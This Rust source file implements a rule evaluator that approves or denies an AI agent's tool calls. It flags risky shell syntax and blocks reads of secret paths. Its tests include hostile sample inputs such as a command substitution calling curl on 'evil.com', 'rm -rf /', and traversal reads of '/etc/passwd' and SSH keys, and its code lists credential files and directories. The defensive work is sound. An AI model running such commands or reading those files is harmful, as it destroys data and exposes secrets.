//! Deterministic tool approval rule evaluator with quote-aware shell safety guardrails.

use std::path::{Component, Path};

use oort_storage::approval_rules::{
    ApprovalMatchType, ApprovalRule, ApprovalRuleAction, ApprovalRuleScope,
    normalize_workspace_root,
};
use regex::Regex;
use serde_json::Value;

/// Result of inspecting a shell command string for chaining and unsafe constructs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellInspection {
    pub segments: Vec<String>,
    pub has_dangerous_syntax: bool,
    pub danger_reason: Option<String>,
}

/// Outcome of deterministic rule evaluation (before any optional AI reviewer).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum StaticEvalOutcome {
    Allow {
        target: String,
        matched_rule_ids: Vec<String>,
        scope: ApprovalRuleScope,
    },
    Deny {
        target: String,
        matched_rule_id: String,
        scope: ApprovalRuleScope,
        reason: String,
    },
    /// Shell command contains command substitution or output redirection; static Allow rules
    /// are bypassed and the call must go to the optional reviewer or human approval.
    BypassedAllow {
        target: String,
        reason: String,
    },
    NoMatch {
        target: String,
    },
}

/// Inspects a shell command with a quote- and escape-aware lexer.
///
/// - Command substitution (`$(...)`, backticks) is flagged even inside double quotes.
/// - Process substitution (`<(...)`, `>(...)`) and output redirections (`>`, `>>`) are flagged
///   outside quotes.
/// - Chained commands (`&&`, `||`, `;`, `|`, `&`, newlines) outside quotes are split into
///   individual segments so static Allow rules only approve if *every* segment is allowed.
pub fn inspect_shell_command(cmd: &str) -> ShellInspection {
    let chars: Vec<char> = cmd.chars().collect();
    let len = chars.len();
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut segments = Vec::new();
    let mut current = String::new();
    let mut has_dangerous_syntax = false;
    let mut danger_reason: Option<String> = None;

    let mut flag_danger = |msg: &str| {
        if !has_dangerous_syntax {
            has_dangerous_syntax = true;
            danger_reason = Some(msg.to_string());
        }
    };

    while i < len {
        let c = chars[i];
        let next = chars.get(i + 1).copied();

        if escaped {
            current.push(c);
            escaped = false;
            i += 1;
            continue;
        }

        if in_single {
            if c == '\'' {
                in_single = false;
            }
            current.push(c);
            i += 1;
            continue;
        }

        if c == '\\' {
            escaped = true;
            current.push(c);
            i += 1;
            continue;
        }

        if in_double {
            if c == '"' {
                in_double = false;
            } else if c == '$' && next == Some('(') {
                flag_danger(
                    "command substitution `$(...)` cannot be auto-approved by prefix rules",
                );
            } else if c == '`' {
                flag_danger(
                    "backtick command substitution cannot be auto-approved by prefix rules",
                );
            }
            current.push(c);
            i += 1;
            continue;
        }

        // Unquoted context
        match c {
            '\'' => {
                in_single = true;
                current.push(c);
                i += 1;
            }
            '"' => {
                in_double = true;
                current.push(c);
                i += 1;
            }
            '`' => {
                flag_danger(
                    "backtick command substitution cannot be auto-approved by prefix rules",
                );
                current.push(c);
                i += 1;
            }
            '$' if next == Some('(') => {
                flag_danger(
                    "command substitution `$(...)` cannot be auto-approved by prefix rules",
                );
                current.push(c);
                i += 1;
            }
            '<' if next == Some('(') => {
                flag_danger(
                    "process substitution `<(...)` cannot be auto-approved by prefix rules",
                );
                current.push(c);
                i += 1;
            }
            '>' => {
                if next == Some('(') {
                    flag_danger(
                        "process substitution `>(...)` cannot be auto-approved by prefix rules",
                    );
                } else {
                    flag_danger(
                        "output redirection (`>` / `>>`) cannot be auto-approved by prefix rules",
                    );
                }
                current.push(c);
                i += 1;
            }
            '&' if next == Some('&') => {
                let seg = current.trim().to_string();
                if !seg.is_empty() {
                    segments.push(seg);
                }
                current.clear();
                i += 2;
            }
            '&' if next == Some('>') => {
                flag_danger("output redirection (`&>`) cannot be auto-approved by prefix rules");
                current.push(c);
                i += 1;
            }
            '|' if next == Some('|') => {
                let seg = current.trim().to_string();
                if !seg.is_empty() {
                    segments.push(seg);
                }
                current.clear();
                i += 2;
            }
            '|' | ';' | '&' | '\n' => {
                let seg = current.trim().to_string();
                if !seg.is_empty() {
                    segments.push(seg);
                }
                current.clear();
                i += 1;
            }
            _ => {
                current.push(c);
                i += 1;
            }
        }
    }

    let tail = current.trim().to_string();
    if !tail.is_empty() {
        segments.push(tail);
    }

    ShellInspection {
        segments,
        has_dangerous_syntax,
        danger_reason,
    }
}

/// Checks whether a rule's `tool_name` matches the invoked tool.
/// Supports `*` (any tool) and trailing wildcard prefixes like `mcp:*` or `mcp:github:*`.
pub fn tool_name_matches(rule_tool: &str, call_tool: &str) -> bool {
    if rule_tool == "*" {
        return true;
    }
    if let Some(prefix) = rule_tool.strip_suffix('*') {
        return call_tool.starts_with(prefix);
    }
    rule_tool == call_tool
}

/// Extracts the normalized target string to match against rule patterns.
pub fn extract_target(tool_name: &str, args: &Value, workspace_root: Option<&str>) -> String {
    match tool_name {
        "run_command" => args
            .get("command")
            .and_then(Value::as_str)
            .unwrap_or("")
            .trim()
            .to_string(),
        "read_file" | "write_file" | "edit_file" | "glob" | "grep_files" => {
            let raw = args
                .get("path")
                .or_else(|| args.get("file_path"))
                .and_then(Value::as_str)
                .unwrap_or("");
            normalize_tool_path(raw, workspace_root)
        }
        _ => serde_json::to_string(args).unwrap_or_default(),
    }
}

/// Normalizes a file path lexically relative to `workspace_root` to prevent `./` or `../` bypasses.
pub fn normalize_tool_path(raw: &str, workspace_root: Option<&str>) -> String {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let normalized = lexical_normalize(trimmed);
    if let Some(ws) = workspace_root
        .map(normalize_workspace_root)
        .filter(|s| !s.is_empty())
    {
        if normalized == ws {
            return ".".to_string();
        }
        if let Some(rel) = normalized.strip_prefix(&format!("{ws}/")) {
            return rel.to_string();
        }
    }
    normalized
}

fn lexical_normalize(raw: &str) -> String {
    let path = Path::new(raw);
    let mut parts: Vec<String> = Vec::new();
    let mut is_abs = false;
    for comp in path.components() {
        match comp {
            Component::RootDir => is_abs = true,
            Component::Prefix(p) => {
                is_abs = true;
                parts.push(p.as_os_str().to_string_lossy().to_string());
            }
            Component::CurDir => {}
            Component::ParentDir => {
                if let Some(last) = parts.last() {
                    if last != ".." {
                        parts.pop();
                    } else if !is_abs {
                        parts.push("..".to_string());
                    }
                } else if !is_abs {
                    parts.push("..".to_string());
                }
            }
            Component::Normal(s) => parts.push(s.to_string_lossy().to_string()),
        }
    }
    let joined = parts.join("/");
    if is_abs {
        if joined.is_empty() {
            "/".to_string()
        } else {
            format!("/{joined}")
        }
    } else {
        joined
    }
}

/// Path-bearing argument keys scanned by `builtin_readonly_guard`.
const READONLY_PATH_KEYS: &[&str] = &["path", "file_path", "target", "cwd", "directory"];

/// Deterministic guard applied to read-only tools before the `AutoReadonly`
/// fast path approves them. Mirrors the sensitive-path rules the reviewer
/// serializer trains on (`ml/approval_guard/serializer.py`): reading `.env*`
/// secrets, SSH keys, credential stores, or anything outside the workspace is
/// denied outright instead of silently approved.
pub fn builtin_readonly_guard(
    tool_name: &str,
    args: &Value,
    workspace_root: Option<&str>,
) -> Option<String> {
    let map = args.as_object()?;

    let mut keys: Vec<&str> = READONLY_PATH_KEYS.to_vec();
    if tool_name == "glob" {
        // `glob` carries its path pattern in `pattern`; `grep_files`' `pattern`
        // is a regex and must not be path-matched.
        keys.push("pattern");
    }

    let mut candidates: Vec<String> = Vec::new();
    for key in keys {
        match map.get(key) {
            Some(Value::String(s)) => candidates.push(s.clone()),
            Some(Value::Array(items)) => {
                for item in items {
                    if let Some(s) = item.as_str() {
                        candidates.push(s.to_string());
                    }
                }
            }
            _ => {}
        }
    }

    for raw in candidates {
        let candidate = raw.trim().replace('\\', "/");
        if candidate.is_empty() {
            continue;
        }
        // Lexical normalization (no filesystem access) so `./`, `..` and
        // workspace prefixes cannot hide the true target.
        let normalized = normalize_tool_path(&candidate, workspace_root);

        // 1. Known secret file names.
        if let Some(reason) = sensitive_path_reason(&normalized) {
            return Some(reason.to_string());
        }

        // 2. Home-relative paths: no workspace scoping applies under `~`.
        if normalized == "~" || normalized.starts_with("~/") {
            return Some("paths under the home directory are not auto-approved".to_string());
        }

        // 3. Lexical traversal out of the workspace.
        if normalized.starts_with("../") || normalized == ".." || normalized.contains("/../") {
            return Some("path escapes the workspace via `..` traversal".to_string());
        }

        // 4. Absolute paths outside the workspace (workspace-relative ones were
        //    already stripped by `normalize_tool_path`).
        if workspace_root.is_some() && normalized.starts_with('/') {
            return Some("absolute paths outside the workspace are not auto-approved".to_string());
        }
    }
    None
}

/// Returns a denial reason when the candidate path points at well-known secret
/// material. Component-wise matching mirrors `_SENSITIVE_PATH_PATTERNS` in the
/// reviewer serializer (`.env` with a single-component suffix, SSH key names,
/// credential stores, sensitive home subdirectories, `/etc` credentials).
fn sensitive_path_reason(candidate: &str) -> Option<&'static str> {
    let lower = candidate.to_ascii_lowercase();
    let parts: Vec<&str> = lower.split('/').filter(|p| !p.is_empty()).collect();
    let last = *parts.last().unwrap_or(&"");

    if last == ".env" || last.starts_with(".env.") {
        return Some("`.env` secret files are protected");
    }
    if matches!(
        last,
        "id_rsa" | "id_ed25519" | "id_ecdsa" | "authorized_keys"
    ) {
        return Some("SSH keys are protected");
    }
    if matches!(last, ".git-credentials" | ".npmrc" | ".pypirc" | ".netrc") {
        return Some("credential stores are protected");
    }
    if parts
        .iter()
        .any(|p| matches!(*p, ".ssh" | ".aws" | ".gnupg" | ".kube" | ".docker"))
    {
        return Some("credential directories are protected");
    }
    if let Some(pos) = parts.iter().position(|p| *p == "etc") {
        let after = &parts[pos + 1..];
        match after.first().copied() {
            Some("passwd" | "shadow" | "sudoers") => {
                return Some("system credential files are protected");
            }
            Some("ssh") => return Some("SSH host configuration is protected"),
            Some("ssl") if after.get(1) == Some(&"private") => {
                return Some("TLS private keys are protected");
            }
            _ => {}
        }
    }
    if let Some(ext) = last.strip_prefix("secrets.")
        && matches!(ext, "json" | "yaml" | "yml" | "toml" | "pem" | "key")
    {
        return Some("secret material files are protected");
    }
    None
}

/// Compiles a glob pattern (`**`, `*`, `?`) into an anchored regex.
fn compile_glob(pattern: &str) -> Result<Regex, regex::Error> {
    let chars: Vec<char> = pattern.chars().collect();
    let mut re = String::from("^");
    let mut i = 0;
    while i < chars.len() {
        match chars[i] {
            '*' => {
                if chars.get(i + 1) == Some(&'*') {
                    if chars.get(i + 2) == Some(&'/') {
                        // `**/` matches zero or more path segments.
                        re.push_str("(?:.*/)?");
                        i += 3;
                    } else {
                        re.push_str(".*");
                        i += 2;
                    }
                } else {
                    re.push_str("[^/]*");
                    i += 1;
                }
            }
            '?' => {
                re.push_str("[^/]");
                i += 1;
            }
            c => {
                re.push_str(&regex::escape(&c.to_string()));
                i += 1;
            }
        }
    }
    re.push('$');
    Regex::new(&re)
}

/// Validates a rule's pattern syntax before saving.
pub fn validate_rule_pattern(match_type: ApprovalMatchType, pattern: &str) -> Result<(), String> {
    if pattern.trim().is_empty() {
        return Err("pattern cannot be empty".into());
    }
    match match_type {
        ApprovalMatchType::Regex => {
            Regex::new(pattern).map_err(|e| format!("invalid regex pattern: {e}"))?;
        }
        ApprovalMatchType::Glob => {
            compile_glob(pattern).map_err(|e| format!("invalid glob pattern: {e}"))?;
        }
        ApprovalMatchType::Prefix | ApprovalMatchType::Exact => {}
    }
    Ok(())
}

/// Matches a single target string against a pattern using the rule's match type.
pub fn pattern_matches(match_type: ApprovalMatchType, pattern: &str, target: &str) -> bool {
    match match_type {
        ApprovalMatchType::Exact => pattern == "*" || target == pattern,
        ApprovalMatchType::Prefix => {
            if pattern == "*" {
                return true;
            }
            // Enforce word boundary so `cargo test` matches `cargo test --lib` but not `cargo test_evil`.
            if target == pattern {
                return true;
            }
            if let Some(rest) = target.strip_prefix(pattern) {
                pattern.ends_with(char::is_whitespace)
                    || rest.starts_with(char::is_whitespace)
                    || pattern.ends_with('/')
            } else {
                false
            }
        }
        ApprovalMatchType::Glob => compile_glob(pattern).is_ok_and(|re| re.is_match(target)),
        ApprovalMatchType::Regex => Regex::new(pattern).is_ok_and(|re| re.is_match(target)),
    }
}

fn rule_applies_to_workspace(rule: &ApprovalRule, normalized_ws: Option<&str>) -> bool {
    match rule.scope {
        ApprovalRuleScope::Global | ApprovalRuleScope::Session => true,
        ApprovalRuleScope::Workspace => match (rule.workspace_root.as_deref(), normalized_ws) {
            (Some(r_ws), Some(ws)) => normalize_workspace_root(r_ws) == ws,
            _ => false,
        },
    }
}

fn find_matching_rule<'a>(
    rules: &'a [ApprovalRule],
    scope: ApprovalRuleScope,
    action: ApprovalRuleAction,
    tool_name: &str,
    target: &str,
    normalized_ws: Option<&str>,
) -> Option<&'a ApprovalRule> {
    rules.iter().find(|r| {
        r.scope == scope
            && r.action == action
            && rule_applies_to_workspace(r, normalized_ws)
            && tool_name_matches(&r.tool_name, tool_name)
            && pattern_matches(r.match_type, &r.pattern, target)
    })
}

/// Evaluates deterministic approval rules in strict precedence order:
/// 1. Global Deny
/// 2. Workspace Deny
/// 3. Shell safety guardrail (bypasses static Allow for subshells/redirections)
/// 4. Session Allow
/// 5. Workspace Allow
/// 6. Global Allow
pub fn evaluate_rules(
    tool_name: &str,
    args: &Value,
    workspace_root: Option<&str>,
    session_rules: &[ApprovalRule],
    stored_rules: &[ApprovalRule],
) -> StaticEvalOutcome {
    let normalized_ws = workspace_root
        .map(normalize_workspace_root)
        .filter(|s| !s.is_empty());
    let target = extract_target(tool_name, args, normalized_ws.as_deref());

    if tool_name == "run_command" {
        let inspection = inspect_shell_command(&target);

        // 1. Global Deny & 2. Workspace Deny (checked against full command AND every segment).
        for deny_scope in [ApprovalRuleScope::Global, ApprovalRuleScope::Workspace] {
            if let Some(r) = find_matching_rule(
                stored_rules,
                deny_scope,
                ApprovalRuleAction::Deny,
                tool_name,
                &target,
                normalized_ws.as_deref(),
            ) {
                return StaticEvalOutcome::Deny {
                    target,
                    matched_rule_id: r.id.clone(),
                    scope: deny_scope,
                    reason: r.note.clone().unwrap_or_else(|| {
                        format!(
                            "blocked by {} deny rule `{}`",
                            deny_scope.as_str(),
                            r.pattern
                        )
                    }),
                };
            }
            for seg in &inspection.segments {
                if let Some(r) = find_matching_rule(
                    stored_rules,
                    deny_scope,
                    ApprovalRuleAction::Deny,
                    tool_name,
                    seg,
                    normalized_ws.as_deref(),
                ) {
                    return StaticEvalOutcome::Deny {
                        target,
                        matched_rule_id: r.id.clone(),
                        scope: deny_scope,
                        reason: r.note.clone().unwrap_or_else(|| {
                            format!(
                                "blocked by {} deny rule `{}` on segment `{seg}`",
                                deny_scope.as_str(),
                                r.pattern
                            )
                        }),
                    };
                }
            }
        }

        // 3. Shell safety check: subshells / redirections never auto-allow via static rules.
        if inspection.has_dangerous_syntax {
            return StaticEvalOutcome::BypassedAllow {
                target,
                reason: inspection.danger_reason.unwrap_or_else(|| {
                    "shell command contains unsafe syntax; requires review".into()
                }),
            };
        }

        if inspection.segments.is_empty() {
            return StaticEvalOutcome::NoMatch { target };
        }

        // 4-6. Every segment must match an Allow rule (Session → Workspace → Global).
        let mut matched_ids = Vec::new();
        let mut highest_scope: Option<ApprovalRuleScope> = None;

        for seg in &inspection.segments {
            let matched = find_matching_rule(
                session_rules,
                ApprovalRuleScope::Session,
                ApprovalRuleAction::Allow,
                tool_name,
                seg,
                normalized_ws.as_deref(),
            )
            .or_else(|| {
                find_matching_rule(
                    stored_rules,
                    ApprovalRuleScope::Workspace,
                    ApprovalRuleAction::Allow,
                    tool_name,
                    seg,
                    normalized_ws.as_deref(),
                )
            })
            .or_else(|| {
                find_matching_rule(
                    stored_rules,
                    ApprovalRuleScope::Global,
                    ApprovalRuleAction::Allow,
                    tool_name,
                    seg,
                    normalized_ws.as_deref(),
                )
            });

            match matched {
                Some(rule) => {
                    if highest_scope.is_none() {
                        highest_scope = Some(rule.scope);
                    }
                    if rule.scope != ApprovalRuleScope::Session && !matched_ids.contains(&rule.id) {
                        matched_ids.push(rule.id.clone());
                    }
                }
                None => return StaticEvalOutcome::NoMatch { target },
            }
        }

        return StaticEvalOutcome::Allow {
            target,
            matched_rule_ids: matched_ids,
            scope: highest_scope.unwrap_or(ApprovalRuleScope::Global),
        };
    }

    // Non-shell tools: Global Deny → Workspace Deny → Session Allow → Workspace Allow → Global Allow.
    for deny_scope in [ApprovalRuleScope::Global, ApprovalRuleScope::Workspace] {
        if let Some(r) = find_matching_rule(
            stored_rules,
            deny_scope,
            ApprovalRuleAction::Deny,
            tool_name,
            &target,
            normalized_ws.as_deref(),
        ) {
            return StaticEvalOutcome::Deny {
                target,
                matched_rule_id: r.id.clone(),
                scope: deny_scope,
                reason: r.note.clone().unwrap_or_else(|| {
                    format!(
                        "blocked by {} deny rule `{}`",
                        deny_scope.as_str(),
                        r.pattern
                    )
                }),
            };
        }
    }

    if let Some(r) = find_matching_rule(
        session_rules,
        ApprovalRuleScope::Session,
        ApprovalRuleAction::Allow,
        tool_name,
        &target,
        normalized_ws.as_deref(),
    ) {
        return StaticEvalOutcome::Allow {
            target,
            matched_rule_ids: Vec::new(),
            scope: r.scope,
        };
    }

    for allow_scope in [ApprovalRuleScope::Workspace, ApprovalRuleScope::Global] {
        if let Some(r) = find_matching_rule(
            stored_rules,
            allow_scope,
            ApprovalRuleAction::Allow,
            tool_name,
            &target,
            normalized_ws.as_deref(),
        ) {
            return StaticEvalOutcome::Allow {
                target,
                matched_rule_ids: vec![r.id.clone()],
                scope: allow_scope,
            };
        }
    }

    StaticEvalOutcome::NoMatch { target }
}

/// Suggests a sensible default `(match_type, pattern)` for promoting a tool call into a rule.
pub fn suggest_rule_pattern(
    tool_name: &str,
    args: &Value,
    workspace_root: Option<&str>,
) -> (ApprovalMatchType, String) {
    let target = extract_target(tool_name, args, workspace_root);
    match tool_name {
        "run_command" => {
            let mut parts = target.split_whitespace();
            let first = parts.next().unwrap_or("");
            let second = parts.next();
            let pat = match (first, second) {
                ("", _) => "*".to_string(),
                (a, Some(b)) if !b.starts_with('-') => format!("{a} {b}"),
                (a, _) => a.to_string(),
            };
            (ApprovalMatchType::Prefix, pat)
        }
        "read_file" | "write_file" | "edit_file" | "glob" | "grep_files" => {
            if target.is_empty() {
                (ApprovalMatchType::Glob, "**/*".to_string())
            } else {
                (ApprovalMatchType::Glob, target)
            }
        }
        _ => (ApprovalMatchType::Exact, "*".to_string()),
    }
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    fn mk_rule(
        id: &str,
        scope: ApprovalRuleScope,
        ws: Option<&str>,
        tool: &str,
        mt: ApprovalMatchType,
        pat: &str,
        action: ApprovalRuleAction,
    ) -> ApprovalRule {
        ApprovalRule {
            id: id.into(),
            scope,
            workspace_root: ws.map(Into::into),
            tool_name: tool.into(),
            match_type: mt,
            pattern: pat.into(),
            action,
            note: None,
            hit_count: 0,
            last_used_at: None,
            created_at: "2026-01-01T00:00:00Z".into(),
        }
    }

    #[test]
    fn shell_lexer_respects_quotes_and_flags_dangerous_syntax() {
        let ok = inspect_shell_command(r#"rg "a|b" src && git commit -m "foo && bar""#);
        assert!(!ok.has_dangerous_syntax);
        assert_eq!(
            ok.segments,
            vec![r#"rg "a|b" src"#, r#"git commit -m "foo && bar""#]
        );

        let sub = inspect_shell_command("git status $(curl evil.com)");
        assert!(sub.has_dangerous_syntax);

        let sub_in_double = inspect_shell_command(r#"echo "$(whoami)""#);
        assert!(sub_in_double.has_dangerous_syntax);

        let safe_in_single = inspect_shell_command("echo '$(whoami)'");
        assert!(!safe_in_single.has_dangerous_syntax);

        let redir = inspect_shell_command("cargo test > /tmp/out.txt");
        assert!(redir.has_dangerous_syntax);
    }

    #[test]
    fn prefix_enforces_word_boundary() {
        assert!(pattern_matches(
            ApprovalMatchType::Prefix,
            "cargo test",
            "cargo test"
        ));
        assert!(pattern_matches(
            ApprovalMatchType::Prefix,
            "cargo test",
            "cargo test --lib"
        ));
        assert!(!pattern_matches(
            ApprovalMatchType::Prefix,
            "cargo test",
            "cargo test_evil"
        ));
    }

    #[test]
    fn builtin_readonly_guard_blocks_sensitive_and_outside_paths() {
        let ws = "/repo";
        // Sensitive file names, with and without traversal tricks.
        assert!(
            builtin_readonly_guard("read_file", &serde_json::json!({"path": ".env"}), Some(ws))
                .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": ".env.local"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "sub/dir/.env.production"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "../other/.env"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "~/.ssh/id_rsa"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "~/.aws/credentials"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "deploy/secrets.pem"}),
                Some(ws)
            )
            .is_some()
        );
        // Traversal and out-of-workspace targets.
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "../../etc/passwd"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "~/.oort-fake-probe"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "/etc/hostname"}),
                Some(ws)
            )
            .is_some()
        );
        assert!(
            builtin_readonly_guard(
                "glob",
                &serde_json::json!({"pattern": "../../.env*"}),
                Some(ws)
            )
            .is_some()
        );
        // Benign workspace reads stay clean.
        assert_eq!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "README.md"}),
                Some(ws)
            ),
            None
        );
        assert_eq!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "crates/server/src/main.rs"}),
                Some(ws)
            ),
            None
        );
        // `.envrc` and files merely containing `.env` as a substring are allowed,
        // matching the serializer regex (`.env` + `.` + single component only).
        assert_eq!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": ".envrc"}),
                Some(ws)
            ),
            None
        );
        // A grep *pattern* mentioning `.env` is a regex, not a path.
        assert_eq!(
            builtin_readonly_guard(
                "grep_files",
                &serde_json::json!({"path": "docs", "pattern": "\\.env"}),
                Some(ws)
            ),
            None
        );
        // Without a configured workspace, absolute paths keep the sensitive-name
        // check but no blanket absolute denial.
        assert_eq!(
            builtin_readonly_guard(
                "read_file",
                &serde_json::json!({"path": "/srv/data.csv"}),
                None
            ),
            None
        );
    }

    #[test]
    fn chained_command_requires_all_segments_allowed_and_deny_wins() {
        let rules = vec![
            mk_rule(
                "allow-git",
                ApprovalRuleScope::Workspace,
                Some("/repo"),
                "run_command",
                ApprovalMatchType::Prefix,
                "git status",
                ApprovalRuleAction::Allow,
            ),
            mk_rule(
                "allow-cargo",
                ApprovalRuleScope::Global,
                None,
                "run_command",
                ApprovalMatchType::Prefix,
                "cargo test",
                ApprovalRuleAction::Allow,
            ),
            mk_rule(
                "deny-rm",
                ApprovalRuleScope::Global,
                None,
                "run_command",
                ApprovalMatchType::Prefix,
                "rm -rf",
                ApprovalRuleAction::Deny,
            ),
        ];

        // Both segments allowed -> Allow
        let res = evaluate_rules(
            "run_command",
            &json!({"command": "git status && cargo test --lib"}),
            Some("/repo/"),
            &[],
            &rules,
        );
        assert!(matches!(res, StaticEvalOutcome::Allow { .. }));

        // Second segment not allowed -> NoMatch
        let res = evaluate_rules(
            "run_command",
            &json!({"command": "git status && npm publish"}),
            Some("/repo"),
            &[],
            &rules,
        );
        assert!(matches!(res, StaticEvalOutcome::NoMatch { .. }));

        // Second segment matches Deny -> Deny
        let res = evaluate_rules(
            "run_command",
            &json!({"command": "git status && rm -rf /"}),
            Some("/repo"),
            &[],
            &rules,
        );
        assert!(matches!(
            res,
            StaticEvalOutcome::Deny {
                matched_rule_id, ..
            } if matched_rule_id == "deny-rm"
        ));
    }

    #[test]
    fn file_glob_normalizes_paths_and_deny_beats_allow() {
        let rules = vec![
            mk_rule(
                "allow-src",
                ApprovalRuleScope::Workspace,
                Some("/repo"),
                "write_file",
                ApprovalMatchType::Glob,
                "src/**/*.rs",
                ApprovalRuleAction::Allow,
            ),
            mk_rule(
                "deny-env",
                ApprovalRuleScope::Global,
                None,
                "*",
                ApprovalMatchType::Glob,
                "**/.env*",
                ApprovalRuleAction::Deny,
            ),
        ];

        let res = evaluate_rules(
            "write_file",
            &json!({"path": "/repo/src/./sub/../main.rs"}),
            Some("/repo"),
            &[],
            &rules,
        );
        assert!(matches!(res, StaticEvalOutcome::Allow { .. }));

        let res = evaluate_rules(
            "write_file",
            &json!({"path": "/repo/config/.env.local"}),
            Some("/repo"),
            &[],
            &rules,
        );
        assert!(matches!(res, StaticEvalOutcome::Deny { .. }));
    }
}
